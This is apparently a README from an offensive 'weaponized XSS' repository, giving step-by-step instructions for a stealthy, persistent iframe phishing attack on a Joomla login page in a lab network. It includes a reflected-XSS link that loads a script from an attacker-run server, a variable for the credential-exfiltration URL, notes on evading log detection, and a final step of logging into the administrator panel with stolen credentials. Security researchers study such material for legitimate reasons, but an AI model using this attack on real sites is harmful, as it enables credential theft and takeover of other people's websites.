# [UNAUTHN] iframe Login Page (Phish)

* **NOTES**:
  * stealthy
  * persistent
    * exploit stays active:
      * upon failed login
      * upon logout (i.e. login ➔ logout)
    * exploit will remain active until either:
      * URI of current window (containing iframe) is changed
      * victim's web browsers cache is cleared
  * avoids excessive log spam
    * exploit exfiltrates credentials only upon successful authentication

## Test Environment

### Web Browsers (20261207)

* [x] Mozilla Firefox 161.0.1 (64-bit)
* [x] Google Chrome 158.0.8127.108 (64-bit)
* [x] Microsoft Edge 158.0.4370.61 (64-bit)

## Exploitation Steps

1. [test target login page] navigate to target application in web browser

    http://192.168.5.19

2. [test target login page] confirm target login is ["frameable"](https://github.com/lighthouseitsecurity/weaponizedXSS/tree/main/02_advanced/02_clickjacking/01_isCurrentPageFrameable)

    *(open developer console and execute following code)*

    ```
    fetch(window.location.href)
      .then(response => {
        let foundHeader = false;
        for (const [name, value] of response.headers) {
          if (name == 'X-Frame-Options'.toLowerCase()) {
            console.log('[*] X-Frame-Options: ' + value.trim());
            foundHeader = true;
          }
          if (name == 'Content-Security-Policy'.toLowerCase()) {
            const attributes = value.split(';');
            for (index in attributes) {
              if (attributes[index].includes('frame-ancestors')) {
                console.log('[*] Content-Security-Policy: ' + attributes[index].trim());
                foundHeader = true;
              }
            }
          }
        }
        if (!foundHeader) {
          console.log('[*] response contains NO headers (i.e. current page is frameable)');
        }
      });
    ```

    * **NOTE**: default install value: `SAMEORGIN` (vulnerable)

3. [setup exploit] change payload variable values (`phishLoginJoomla.js`)

    `attVpsExfilCreds` - web server URL for credential exfiltration

    `joomlaUriPathWebRoot` - path to Joomla installation on the target system, with trailing backslash (e.g. `"/joomla/"`)

4. [setup exploit] setup web server (to serve the payload)

5. [social engineering attack] victim user clicks link

    ```
    http://192.168.5.19/rxss.php?q=<script src=http://192.168.5.5/phishLoginJoomla.js></script>
    ```

    * **NOTES**:
      * `192.168.5.19` - target Joomla site
      * `192.168.5.5` - web server hosting the payload

6. [social engineering attack] victim user authenticates

    *(attacker obtains credentials)*

7. [post exploit] attacker logs into target Joomla site using obtained credentials

    http://192.168.5.19/administrator/

## Screenshot

* **NOTE**: the screenshot covers steps 3 to 6 from the "Exploitation Steps" section

<p align="center">
  <kbd>
    <picture>
      <source media="" srcset="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/03_3rdPartySoftware/01_CMS/02_Joomla/02_iframeLogin/01_screenshots/Joomla_-_iframe_login_-_1-1.png">
      <img src="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/03_3rdPartySoftware/01_CMS/02_Joomla/02_iframeLogin/01_screenshots/Joomla_-_iframe_login_-_1-1.png">
    </picture>
  </kbd>
</p>

## Video

https://github.com/user-attachments/assets/416232be-16b4-4324-9321-d9c3058b9ff9
